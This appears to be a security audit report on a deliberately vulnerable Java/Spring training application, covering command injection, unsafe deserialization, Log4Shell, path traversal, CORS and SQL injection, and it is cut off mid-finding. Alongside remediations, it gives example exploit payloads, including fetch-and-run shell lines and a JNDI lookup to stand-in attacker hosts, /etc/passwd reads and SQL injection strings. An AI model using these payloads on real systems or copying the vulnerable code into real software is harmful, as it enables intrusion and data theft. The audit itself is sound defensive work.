
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated Java RMI registry exposes bind/lookup on port 1099 (deserialization / stub spoofing attack surface)
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```java
        try {
            Server obj = new Server();
            Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
            LocateRegistry.createRegistry(1099);
            Registry registry = LocateRegistry.getRegistry();
            registry.bind("Hello", stub);
```
- **Explanation**: The server starts the Java RMI registry with `LocateRegistry.createRegistry(1099)` and exports the remote object with `UnicastRemoteObject.exportObject(obj, 0)`, which listens on an ephemeral port on **all** interfaces. Neither the registry nor the exported endpoint is protected in any way: the RMI registry protocol has no authentication, no integrity protection and no transport encryption, and this code installs no `RMIClientSocketFactory`/`RMIServerSocketFactory` (e.g. SSL) or custom `Registry` filter. Any host that can reach TCP/1099 can therefore:

  1. Call `rebind("Hello", <attacker stub>)`, replacing the legitimate binding so that every client that looks up `Hello` receives an attacker-controlled remote reference and connects to an attacker-chosen object/port (stub spoofing / man-in-the-middle of all RMI calls).
  2. Interact with the registry and remote objects using the raw JRMP protocol, which deserializes arbitrary objects sent by the peer. With any gadget chain on the classpath (or via remote codebase loading), this leads to unauthenticated remote code execution — this is exactly the class of flaw exercised by ysoserial/RMI exploit tooling, and it is why such an exposed 1099 endpoint is routinely treated as an RCE foothold.

  Because the registry is created on the default port and bound to all interfaces with no ACLs, exposure is often accidental (e.g. behind a permissive container/host firewall rule), turning a benign "sayHello" demo into a full remote compromise of the JVM.

  Remediation: never expose the registry/remote objects to untrusted networks; restrict binding to `localhost`/a private interface, place RMI behind TLS with authenticated `RMIServerSocketFactory`/`RMIClientSocketFactory`, use a security manager / RMI socket factories with an allow-list of classes, or replace RMI with an authenticated transport. If JRMP must be used, enable serialization filters (`-Djdk.rmi.registry.filter` / `ObjectInputFilter`) and keep the JVM and libraries patched.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/codeinject")
    public String codeInject(String filepath) throws IOException {

        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
        return WebUtils.convertStreamToString(process.getInputStream());
```
- **Explanation**: The user-controlled `filepath` query parameter is concatenated directly into the argument of `sh -c`. Because the string is interpreted by a shell (not `exec`-style argv), any shell metacharacter in the parameter breaks out of the intended `ls -la` command. An unauthenticated attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd`, `...?filepath=/tmp;id;wget http://evil/x.sh -O-|sh`, or use backticks/`$(...)`/newline/pipes to run arbitrary commands as the JVM user, then read the output directly through the HTTP response (full command execution + data exfiltration, lateral movement, web-shell persistence).

### [CRITICAL] OS Command Injection via untrusted `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The raw `Host` request header — fully attacker-controlled and not validated against any allowlist — is concatenated into a shell command line. A request such as `GET /codeinject/host` with `Host: x;cat /etc/passwd` (or `Host: x -o /tmp/pwn;sh /tmp/pwn`, or `Host: \`id\``) causes the server to execute arbitrary commands and returns the result in the response body. This is exploitable by anyone who can send the header, including via DNS-rebinding/HTTP request-smuggling style attacks from a client script; the attacker also inherits the ability to make the server issue outbound requests (SSRF) to arbitrary hosts.

### [MEDIUM] Blacklist-filtered input still concatenated into `sh -c` command line
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
        String filterFilePath = SecurityUtil.cmdFilter(filepath);
        if (null == filterFilePath) {
            return "Bad boy. I got u.";
        }
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The only protection is a deny-list sanitizer (`SecurityUtil.cmdFilter`) applied to attacker-controlled input that is afterwards still concatenated into a `sh -c` string. Deny-lists for shell metacharacters are routinely bypassable (unlisted characters such as newline/CR, tabs, `$'...'`, quotes, glob expansion, `--` option injection into `ls`, or characters normalized differently between the filter and the shell), and any single missed metacharacter restores full RCE. The endpoint also fails open in spirit: it relies on the sanitizer being perfect rather than dropping the shell entirely. The safe pattern is `new ProcessBuilder("ls", "-la", filepath)` (no shell) with strict allowlist validation of `filepath`.

## src/main/java/org/joychou/controller/Cors.java

### [CRITICAL] Reflected `Origin` in `Access-Control-Allow-Origin` with credentials enabled (CORS origin-trust vulnerability)
- **File**: `src/main/java/org/joychou/controller/Cors.java:26`
- **CWE**: CWE-942
- **Evidence**:
```java
    @GetMapping("/vuln/origin")
    public String vuls1(HttpServletRequest request, HttpServletResponse response) {
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
        return info;
    }
```
- **Explanation**: The endpoint copies the attacker-controlled `Origin` request header verbatim into the `Access-Control-Allow-Origin` response header and simultaneously sets `Access-Control-Allow-Credentials: true`. Because the origin is echoed back unconditionally, the browser's same-origin policy is effectively disabled for credentialed requests. An attacker hosts a page on `https://evil.tld` that runs `fetch('https://victim.example/cors/vuln/origin', {credentials: 'include'})` (or an `XMLHttpRequest` with `withCredentials = true`). The victim's browser sends the session cookie, the server reflects `Origin: https://evil.tld`, and the browser hands the fully authenticated response body to the attacker's script. Since the endpoint is a GET, no preflight is required, so the attack is fully automatic and silent. This turns any authenticated endpoint behind this pattern into a data-exfiltration primitive (account/session data read across domains) and, when the same pattern is combined with `allowCredentials` on state-changing routes, also enables cross-origin write attacks that bypass CSRF tokens.

### [LOW] Unrestricted wildcard CORS policy on `/cors/vuln/setHeader`
- **File**: `src/main/java/org/joychou/controller/Cors.java:33`
- **CWE**: CWE-942
- **Evidence**:
```java
    @GetMapping("/vuln/setHeader")
    public String vuls2(HttpServletResponse response) {
        // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
        response.setHeader("Access-Control-Allow-Origin", "*");
        return info;
    }
```
- **Explanation**: The response header `Access-Control-Allow-Origin: *` allows *any* web origin to read this endpoint's response from a victim's browser. Credentials are not sent (`Access-Control-Allow-Credentials` is absent, and browsers refuse cookies with `*`), so the current impact is limited to disclosure of the hard-coded data returned here. However, this is a concrete insecure CORS configuration: any future change to this handler (returning user/session/PII data, or adding `Access-Control-Allow-Credentials` elsewhere in a filter/interceptor chain) immediately becomes a cross-origin data-disclosure vulnerability, and the wildcard also removes the browser as a barrier for scraping this endpoint from third-party pages.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java Deserialization of User-Controlled Cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The `rememberMe` cookie is attacker-controlled, Base64-decoded and fed directly into a raw `ObjectInputStream.readObject()` with no class filtering, no `ObjectInputFilter`, and no integrity/authentication check (no MAC, no encryption key). An attacker crafts a gadget chain (e.g. `ysoserial CommonsCollections5`) that executes arbitrary OS commands when deserialized. Because the endpoint is unauthenticated and reachable at `/deserialize/rememberMe/vuln`, this yields trivial remote code execution on the server (as documented in the Javadoc itself: `open -a Calculator`).

### [CRITICAL] Jackson Polymorphic Deserialization with Default Typing Enabled on Raw Request Input
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping("/jackson")
    public void Jackson(String payload) {
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` makes Jackson honour the `@class` / `[type, {...}]` metadata embedded in JSON, so the class to instantiate is chosen by the attacker. The `payload` parameter comes straight from the HTTP request. An attacker sends a payload such as `["org.jsecurity.realm.jndi.JndiRealmFactory", {"jndiNames":"ldap://attacker:1389/x"}]` (as noted in the comment above the method) or other known gadgets (`com.sun.rowset.JdbcRowSetImpl`, c3p0, Spring, etc.) to trigger JNDI lookups / arbitrary class instantiation and remote code execution. There is no `activateDefaultTyping(LaissezFaireSubTypeValidator...)` scoping, no allow-list (`PolymorphicTypeValidator`) and no authentication on this route.

### [HIGH] Deserialization Protection Relies on a Class Blacklist (Bypassable)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
        try {
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
            in.close();
        } catch (InvalidClassException e) {
            logger.info(e.toString());
            return e.toString();
        }
```
- **Explanation**: Untrusted cookie bytes are still fully deserialized; the only control is `AntObjectInputStream`, a deny-list of class names. Deny-lists for deserialization are inherently bypassable — any gadget class not enumerated (a different library version, `commons-collections4`, `groovy`, `c3p0`, JDK-only chains such as `TemplatesImpl`/`ServiceLoader`-based ones, or a chain composed of permitted classes) will be instantiated, restoring RCE. In addition, only `InvalidClassException` is caught: any other exception thrown while a payload object is being constructed (`readObject` side effects happen *before* filtering completes in most chains) still triggers the gadget, and the handler echoes exception internals back to the attacker, leaking classpath/filter information useful for building a bypass. The fix is an allow-list (`ValidatingObjectInputStream`/`ObjectInputFilter` with accepted classes) plus authenticated/encrypted cookie values.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson unsafe deserialization (AutoType) leading to Remote Code Execution

- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
    @ResponseBody
    public String Deserialize(@RequestBody String params) {
        // 如果Content-Type不设置application/json格式，post数据会被url编码
        try {
            // 将post提交的string转换为json
            JSONObject ob = JSON.parseObject(params);
            return ob.get("name").toString();
        } catch (Exception e) {
            return e.toString();
        }
    }
```
- **Explanation**: The raw, attacker-controlled HTTP request body is handed directly to `JSON.parseObject(String)` with no type whitelist/`ParserConfig` safe-mode configuration. Fastjson resolves the `@type` property and instantiates the named class, invoking its setters/`Feature.SupportNonPublicField`-style field population. An attacker sends a payload such as the `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` gadget that is literally embedded in this very file (line 32), or `com.sun.rowset.JdbcRowSetImpl` / `Jdk7u21` / `BCEL` style gadgets, to load attacker-supplied bytecode and execute arbitrary commands on the server (`open -a Calculator` in the sample payload). Depending on the linked fastjson version, this is either unconditionally exploitable (< 1.2.25 / 1.2.47 cache-poisoning / ≤ 1.2.68 autoType-bypass chains) or exploitable whenever autoType is enabled. Impact: full remote code execution in the context of the application user, data theft and server compromise.

### [LOW] Stack trace / internal exception details reflected to the client

- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Parsing errors from the deserializer are serialized straight back into the HTTP response. Because fastjson exceptions embed the target class name, parser feature list and expected types, an attacker can use this endpoint as an oracle to enumerate classes/paths and confirm gadget availability while iterating over exploit payloads, which materially lowers the effort required to build a working RCE chain against the flaw above.

## src/main/java/org/joychou/controller/FileUpload.java

## Findings

### [CRITICAL] Path Traversal / Arbitrary File Write via Unsanitized `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
        try {
            // Get the file and save it somewhere
            byte[] bytes = file.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: The client-supplied multipart filename is concatenated directly into the destination path with no normalization, canonicalization or `filename` stripping. `Files.write()` follows `..` segments, so an attacker sends `filename="../../../../opt/tomcat/webapps/ROOT/shell.jsp"` (or `/root/.ssh/authorized_keys`, a cron file, a Spring config, etc.) and writes fully attacker-controlled bytes anywhere the JVM process can write. Combined with the total absence of extension/content validation in this endpoint (see next finding), this yields an unauthenticated webshell → remote code execution.

### [HIGH] Unrestricted File Upload – No Type or Extension Validation on `/file/upload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50`
- **CWE**: CWE-434
- **Evidence**:
```java
    @PostMapping("/upload")
    public String singleFileUpload(@RequestParam("file") MultipartFile file,
                                   RedirectAttributes redirectAttributes) {
        if (file.isEmpty()) {
```
- **Explanation**: This handler persists any file, of any extension and any content (`.jsp`, `.jspx`, `.war`, `.html`, `.sh`, binary payloads) using the attacker-chosen original name. There is no whitelist, no MIME check, no image parsing (unlike `/file/upload/picture`). Any endpoint that later serves files from `/tmp/` (static handler, `ResourceHttpRequestHandler`, a download controller, or a same-box web server) will execute/serve the payload — e.g. stored XSS via `text/html`, or RCE if the directory is a webroot or is picked up by an interpreter. It also enables unbounded disk consumption (no size cap here beyond container limits).

### [HIGH] Arbitrary File Deletion via Traversal in `deleteFile()` Built From User Filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```java
        String filePath = UPLOADED_FOLDER + fileName;
        File excelFile = convert(multifile);
...
        if (!suffixFlag) {
            logger.error("[-] Suffix error: " + Suffix);
            deleteFile(filePath);
            return "Upload failed. Illeagl picture.";
        }
```
```java
    private void deleteFile(String filePath) {
        File delFile = new File(filePath);
        if(delFile.isFile() && delFile.exists()) {
            if (delFile.delete()) {
```
- **Explanation**: `filePath` is `"/tmp/" + attacker-controlled filename` and is passed straight to `deleteFile()`, which performs a raw `File.delete()`. Sending `file` with name `../../../../root/.ssh/authorized_keys` (or `../../../etc/crontab`, `../../../home/app/.bashrc`, application property/keystore files) makes the resolved path leave `/tmp` because `..` cannot climb above `/` — the JVM then deletes an arbitrary file writable by the process user. This is triggerable unauthenticated on every failed suffix/MIME check (lines 107, 125, 136, 148), giving a reliable destructive-DoS / security-control-removal primitive (e.g. delete auth keys, lock files, or the app's own logs to erase traces).

### [MEDIUM] Path Traversal in the Picture Upload Write Path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
            byte[] bytes = multifile.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: Although the final suffix must match an image extension, the *directory* portion of `getOriginalFilename()` is never sanitized. `filename="../../../../opt/app/static/img/logo.png"` overwrites/creates files outside `/tmp` (defacement of any `.png/.gif/.jpg` served by the app, or planting a polyglot image+script file, since `ImageIO.read()` accepts a valid image header followed by arbitrary trailing payload). It also lets an attacker clobber existing files to bypass the "new file" assumption and defeat the `isImage` gate on pre-existing paths.

### [LOW] Race Condition on Static `randomFilePath` Causes Cross-Request File Deletion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
    private static String randomFilePath = "";
```
```java
        randomFilePath = UPLOADED_FOLDER + uuid + suffix;
```
```java
        boolean isImageFlag = isImage(excelFile);
        deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is shared mutable static state used to name the validation temp file, yet `deleteFile(randomFilePath)` deletes whatever the *last* request wrote. With two concurrent uploads, request A deletes request B's staged file (and vice-versa), so one user's upload is silently destroyed or its validation `File` object no longer matches the path being cleaned up. This is an unauthenticated integrity/DoS flaw and makes the "validate then write" flow non-atomic; the same file should be passed locally instead of via a static field. Additionally, when the suffix or MIME checks fail (lines 107, 125) only `filePath` is deleted, leaving the staged `randomFilePath` copy of the fully attacker-controlled bytes on disk.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Authentication JWT cookie issued without the HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```java
        String token = JwtUtils.generateTokenByJavaJwt(loginUser);
        Cookie cookie = new Cookie(COOKIE_NAME, token);

        cookie.setMaxAge(86400);    // 1 DAY
        cookie.setPath("/");
        cookie.setSecure(true);
        response.addCookie(cookie);
```
- **Explanation**: `USER_COOKIE` carries the signed JWT that is used by `/jwt/getName` as the identity of the caller, i.e. it is an authentication/session credential. The code sets `Secure` and `Path` but never calls `cookie.setHttpOnly(true)`, so the token is readable from JavaScript (`document.cookie`). Any XSS anywhere on the origin (or any injected script on a page rendered by the app) can exfiltrate the token and reuse it for its full 86400-second lifetime, giving the attacker a persistent, cookie-replayable session bypass — `Secure` only protects confidentiality in transit, it does nothing against same-origin script access.

### [LOW] Authentication cookie issued without a SameSite attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1275
- **Evidence**:
```java
        Cookie cookie = new Cookie(COOKIE_NAME, token);

        cookie.setMaxAge(86400);    // 1 DAY
        cookie.setPath("/");
        cookie.setSecure(true);
        response.addCookie(cookie);
```
- **Explanation**: The token is scoped to `Path=/` and has no `SameSite` restriction (`javax.servlet.Cookie` in this container emits no `SameSite` attribute at all, and no `ResponseCookie`/`Set-Cookie` header is used to add one). Because the browser then attaches `USER_COOKIE` to every cross-site request, any state-changing or state-revealing endpoint that trusts this JWT is CSRF-able: an attacker page can force the victim's browser to issue authenticated requests and, in the case of `/jwt/getName`, read/observe the response of an endpoint that returns identity information. Setting `SameSite=Lax/Strict` (or issuing the cookie via `ResponseCookie` with the attribute) removes the cross-site attachment.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI Lookup Injection via Unsanitized Log Input (CVE-2021-44228)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The `token` request parameter is taken straight from the HTTP query string and handed to Log4j2's logging API without any sanitization. Log4j2 (2.0–2.14.1) evaluates `${...}` lookups inside logged message text, so an attacker can send a payload such as `GET /log4j?token=${jndi:ldap://attacker.com/exp}` (or `${jndi:rmi://...}`, `${jndi:dns://...}` for blind probing, obfuscated with `${${lower:j}ndi:}` / `${${env:VAR:-j}ndi:}` to bypass filters). The attacker-controlled URI triggers a JNDI lookup that resolves to a remote LDAP/RMI server; when combined with a gadget/class factory on the classpath (or a local factory such as `BeanFactory` on JDK < 8u191 paths), this yields remote code execution on the application server, plus SSRF and internal-network/host discovery via the outbound callback. Because the endpoint requires no authentication and accepts a plain GET request, this is trivially exploitable and wormable. The `main()` method at line 25 confirms the intentional PoC pattern, meaning the same sink exists everywhere this logger usage is copied. Fix: upgrade Log4j2 to >= 2.17.1 (and remove the JndiLookup class from the jar if upgrading is impossible), set `-Dlog4j2.formatMsgNoLookups=true`, and never log raw user input.

### [LOW] Reflected Response of Unsanitized User Input
- **File**: `src/main/java/org/joychou/controller/Log4j.java:21`
- **CWE**: CWE-79
- **Evidence**:
```
        return token;
```
- **Explanation**: The raw `token` parameter is echoed back to the response body with no encoding or validation. Under Spring configurations that negotiate `text/html` (e.g., a content-negotiating view resolver or an `Accept`/`produces` override), an attacker can craft a link whose payload is rendered as HTML/JavaScript in the victim's browser, producing reflected XSS and session/token theft. Additionally, the unsanitized value is written verbatim into the log file, enabling CRLF/log-injection style log forgery. Impact is limited if responses are always served as `text/plain`, so severity is LOW, but the pattern is unsafe and should encode/validate input before echoing it.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Unauthenticated Arbitrary File Read via Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
    /**
     * http://localhost:8080/path_traversal/vul?filepath=../../../../../etc/passwd
     */
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
    private String getImgBase64(String imgFile) throws IOException {

        logger.info("Working directory: " + System.getProperty("user.dir"));
        logger.info("File path: " + imgFile);

        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
        } else {
            return "File doesn't exist or is not a file.";
        }
    }
```
- **Explanation**: The `filepath` request parameter is taken directly from the user and passed to `new File(...)` / `Files.readAllBytes(...)` with no canonicalization, no whitelist/allowlist validation, and no confinement to a base directory. An attacker can supply relative traversal sequences (e.g. `?filepath=../../../../etc/passwd`), an absolute path (`?filepath=/etc/shadow`, `?filepath=C:\Windows\win.ini`), or an application-relative escape (e.g. `?filepath=src/main/resources/application.properties`, `../config/jdbc.properties`) to read any file the JVM process can access. Because the contents are returned Base64-encoded in the HTTP response, binary/encoding issues are avoided and exfiltration is trivial. This exposes credentials, keys, session/token files, and configuration secrets, and on Windows or with privileged accounts it can lead to full host compromise. Note the sibling `/path_traversal/sec` endpoint applies `SecurityUtil.pathFilter`, but the `/vul` endpoint completely bypasses it and is mapped on the same router.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via unvalidated QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-94 (Code Injection) / CWE-95 (Eval Injection)
- **Evidence**:
```
    @RequestMapping("/vuln1")
    public String vuln1(HttpServletRequest req) throws Exception{
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw HTTP request body is read verbatim (`WebUtils.getRequestBody(req)`) and passed straight into `ExpressRunner.execute()` as a QLExpress script, with an empty `DefaultContext` and **no** sandbox/hardening enabled (unlike the `/sec` handler, `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(...)` / `addSecureMethod(...)` are never called). Any unauthenticated attacker who can reach `POST /qlexpress/vuln1` gets arbitrary code execution on the JVM host. The comment at the top of the class even demonstrates the exploit path: build a `java.net.URLClassLoader` from an attacker-controlled URL and load/instantiate a remote class (remote class-loading / payload delivery), and equally simple payloads such as `new java.io.File("/etc/passwd").getName()`, `Runtime.getRuntime().exec("...")` via reflection helpers, or `System.getenv()` for secret disclosure all work. Impact: full server compromise, theft of credentials/keys from environment and memory, lateral movement, and data destruction. Note that the reflection/`Runtime` guards only exist in `/sec`; nothing prevents the same scripts from running through `/vuln1`.

**Remediation**: Do not evaluate user-supplied expressions. If dynamic evaluation is unavoidable, use an allow-list of predefined, server-side templates only, and enable strict sandboxing for every code path (`QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)`, `setBlackListFormulas(...)`, restricted class loader), plus authentication/authorization on the endpoint.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection in Runtime.exec endpoint
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **File**: `src/main/java/org/joychou/controller/Rce.java:31`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed unvalidated/unfiltered straight into `Runtime.getRuntime().exec()`. Any unauthenticated attacker who reaches `/rce/runtime/exec` can execute arbitrary operating-system commands with the privileges of the application process (e.g. `?cmd=/bin/sh -c curl http://attacker/x.sh | sh`, reverse shells, reading `/etc/passwd`, writing cron jobs). Command output is echoed back in the HTTP response, giving a full interactive command-execution oracle.

### [CRITICAL] OS Command Injection via ProcessBuilder with shell interpreter
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is handed to `/bin/sh -c`, so the full shell metacharacter syntax (`;`, `|`, `&&`, backticks, `$(...)`) is available. An attacker calling `/rce/ProcessBuilder?cmd=...` obtains arbitrary command execution and the stdout is returned in the response body (the Javadoc even documents the POC `?cmd=whoami`), enabling full host compromise.

### [CRITICAL] Script Injection / Remote Code Execution via Nashorn JavaScript engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is concatenated into a Nashorn `load(...)` statement and evaluated. Two exploitable paths exist: (1) an attacker points it at a URL they control (also an SSRF against internal hosts) containing Java-accessible JavaScript, e.g. `java.lang.Runtime.getRuntime().exec("...")`, which is executed by the server; (2) because the value is injected without escaping, breaking out of the quoted string (`jsurl=a",x=java.lang.Runtime.getRuntime().exec("touch /tmp/pwn` ...) allows inline script injection without needing an external host. This yields unauthenticated remote code execution and arbitrary internal requests.

### [CRITICAL] Unsafe Deserialization (Remote Code Execution) via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
        Yaml y = new Yaml();
        y.load(content);
```
- **Explanation**: `new Yaml()` uses the default `Constructor`, which honors arbitrary global YAML tags such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader ...]`. An attacker supplies a crafted document (the documented `yaml-payload.jar` technique, or any class with a dangerous constructor/setter) via the `content` parameter of `/rce/vuln/yarm`, causing the server to instantiate attacker-chosen classes and download/execute remote code. This is a full, unauthenticated RCE. Note that the sibling `/rce/sec/yarm` handler shows the correct pattern (`new Yaml(new SafeConstructor())`), confirming the unsafeness of the `/vuln/` variant.

### [CRITICAL] Groovy Script Injection / RCE via GroovyShell.evaluate
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is evaluated as a Groovy script with a default `GroovyShell` (no `SecureASTCustomizer` / sandbox). Groovy scripts have full access to `java.lang.Runtime`, so a request such as `/rce/groovy?content="touch /tmp/pwn".execute()` gives the attacker arbitrary command execution — and by extension arbitrary Java code execution (file system access, DB credential theft, outbound connections) — inside the server JVM. The documented POC in the Javadoc confirms the intended (and exploitable) behaviour.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
            Statement statement = con.createStatement();
            String sql = "select * from users where username = '" + username + "'";
            logger.info(sql);
            ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL statement and executed with a plain `Statement`. An attacker controls the query text, e.g. `GET /sqli/jdbc/vuln?username=' or '1'='1` returns every row of the `users` table, and `username=joychou' union select user(),password,null-- ` allows UNION-based exfiltration of arbitrary tables/columns (including credentials from other schemas). Because the code then formats `username` and `password` into the HTTP response (line 72), the full row data is returned to the attacker, turning this into a trivial credential-database dump. Stacked/blind techniques can also be used for time-based enumeration or, depending on DB privileges, for data modification.

### [CRITICAL] SQL Injection from misused PreparedStatement (concatenated SQL)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
            String sql = "select * from users where username = '" + username + "'";
            PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: A `PreparedStatement` is created only *after* the untrusted `username` has already been concatenated into the SQL string, so no `?` placeholders exist and no parameterization occurs. Injection is identical to the raw `Statement` case (`/sqli/jdbc/ps/vuln?username=x' or '1'='1` dumps all users; UNION payloads leak arbitrary data). The result set is echoed to the client including the `password` column, so the injection is directly data-exfiltrating rather than blind-only.

### [HIGH] SQL Injection through MyBatis mapper methods receiving unvalidated input
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
    public List<User> mybatisVuln01(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln01(username);
    }
```
- **Explanation**: The controller forwards raw request input to mapper methods that are explicitly the “vuln” variants (documented in the comments as producing `where username = 'joychou' or '1'='1'`, i.e. `${}` interpolation instead of `#{}`). Any caller of `/sqli/mybatis/vuln01?username=...` can break out of the quoted literal and inject arbitrary SQL; the returned `List<User>` is serialized to JSON, directly disclosing all matched rows (including password fields) to the attacker.

### [HIGH] SQL Injection through MyBatis LIKE-clause mapper
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
    public List<User> mybatisVuln02(@RequestParam("username") String username) {
        return userMapper.findByUserNameVuln02(username);
    }
```
- **Explanation**: The parameter is interpolated inside a quoted `like '%...%'` fragment, so an attacker can terminate the literal (`/sqli/mybatis/vuln02?username=x' or '1'='1`) and append UNION/subquery payloads. Full user table contents are returned in the JSON response, enabling complete credential disclosure.

### [HIGH] SQL Injection via user-controlled ORDER BY column
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
    public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(sort);
    }
```
